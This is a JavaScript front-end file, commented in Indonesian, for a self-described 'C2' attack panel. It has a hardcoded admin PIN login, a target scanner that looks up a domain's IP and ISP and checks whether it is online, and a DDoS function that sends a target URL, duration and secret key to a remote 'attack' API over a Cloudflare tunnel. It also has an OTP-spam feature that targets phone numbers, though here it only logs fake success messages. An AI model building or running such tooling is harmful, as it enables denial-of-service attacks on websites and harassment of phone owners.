// ================= KONFIGURASI =================
const ADMIN_PIN = "1234"; // GANTI PIN LO DI SINI
const VPS_API_URL = "https://ends-richard-intensive-elite.trycloudflare.com/api/attack"; // Link API HP Kedua Lo
const SECRET_KEY = "ollie_gacor_123"; 
// ===============================================

// ================= AUTH LOGIC =================
function verifyPin() {
    const inputPin = document.getElementById('admin-pin').value;
    const errorMsg = document.getElementById('login-error');

    if (inputPin === ADMIN_PIN) {
        localStorage.setItem('c2_admin_auth', 'true');
        const overlay = document.getElementById('login-overlay');
        overlay.style.opacity = '0';
        setTimeout(() => overlay.style.display = 'none', 500);
        logToConsole("Admin Authenticated. Welcome, Owner.");
    } else {
        errorMsg.style.display = 'block';
        document.getElementById('admin-pin').value = '';
        setTimeout(() => errorMsg.style.display = 'none', 2000);
    }
}

window.addEventListener('load', () => {
    if (localStorage.getItem('c2_admin_auth') === 'true') {
        document.getElementById('login-overlay').style.display = 'none';
        logToConsole("Session restored. Welcome back.");
    }
});

function logoutAdmin() {
    localStorage.removeItem('c2_admin_auth');
    location.reload();
}

// ================= UI LOGIC =================
function toggleSidebar() {
    document.getElementById('sidebar').classList.toggle('active');
}

function logToConsole(msg) {
    const c = document.getElementById('console-log');
    c.innerHTML += `<p>> ${msg}</p>`;
    c.scrollTop = c.scrollHeight;
}

// ================= FITUR SCANNER (IP & STATUS) =================
async function scanTarget() {
    let url = document.getElementById('scan-url').value.trim();
    if(!url) return alert("Isi Target URL/Domain dulu bos!");

    // Bersihin format URL buat di-lookup (buang http/https dan slash)
    let cleanUrl = url.replace(/^https?:\/\//i, '').replace(/\/.*$/, '');
    
    logToConsole(`[Scanner] Memindai target: ${cleanUrl}...`);
    
    try {
        // 1. Cari IP & Info Jaringan pake ip-api.com
        const ipRes = await fetch(`http://ip-api.com/json/${cleanUrl}`);
        const ipData = await ipRes.json();

        if (ipData.status === 'success') {
            logToConsole(`[IP INFO] Target IP: ${ipData.query} | ISP: ${ipData.isp} | Negara: ${ipData.country}`);
        } else {
            logToConsole(`[IP ERROR] Domain tidak valid atau API limit.`);
            return;
        }

        // 2. Cek Status Web (UP/DOWN) pake proxy CORS biar gak kena blokir browser
        logToConsole(`[Scanner] Mengecek status server...`);
        const proxyUrl = `https://api.allorigins.win/get?url=${encodeURIComponent('http://' + cleanUrl)}`;
        
        const statusRes = await fetch(proxyUrl);
        
        if (statusRes.ok) {
            logToConsole(`[STATUS] 🟢 TARGET ONLINE (Web masih jalan).`);
        } else {
            logToConsole(`[STATUS] 🔴 TARGET DOWN / TIDAK MERESPON!`);
        }

    } catch (error) {
        logToConsole(`[STATUS] 🔴 TARGET DOWN / TIDAK BISA DIHUBUNGI! (Timeout)`);
    }
}

// ================= DDOS LOGIC =================
async function runDDoS() {
    const url = document.getElementById('ddos-url').value;
    const threads = document.getElementById('ddos-threads').value;
    const time = document.getElementById('ddos-time').value;
    
    if(!url) return alert("Isi Target URL dulu bos!");
    
    logToConsole(`[DDoS] Mengirim perintah ke VPS HP Kedua...`);
    
    try {
        const response = await fetch(VPS_API_URL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ url: url, time: time, key: SECRET_KEY })
        });

        const data = await response.json();
        
        if (data.status === 'success') {
            logToConsole(`[Success] ${data.message}`);
            logToConsole(`[System] VPS sedang menembak target selama ${time} detik.`);
        } else {
            logToConsole(`[Error] ${data.message}`);
        }
    } catch (error) {
        logToConsole(`[Error] Koneksi ke VPS gagal. Pastiin Cloudflare Tunnel nyala!`);
    }
}

// ================= OTP LOGIC (SIMULASI) =================
function runOTP() {
    const phone = document.getElementById('otp-phone').value;
    const count = document.getElementById('otp-count').value;

    if(!phone) return alert("Isi Nomor Target dulu bos!");

    logToConsole(`[OTP] Bypassing API for +${phone}...`);
    logToConsole(`[System] Sending ${count} spam requests...`);
    
    setTimeout(() => {
        logToConsole(`[Success] ${count} OTP telah dikirim. HP target bakal getar terus!`);
    }, 1500);
}
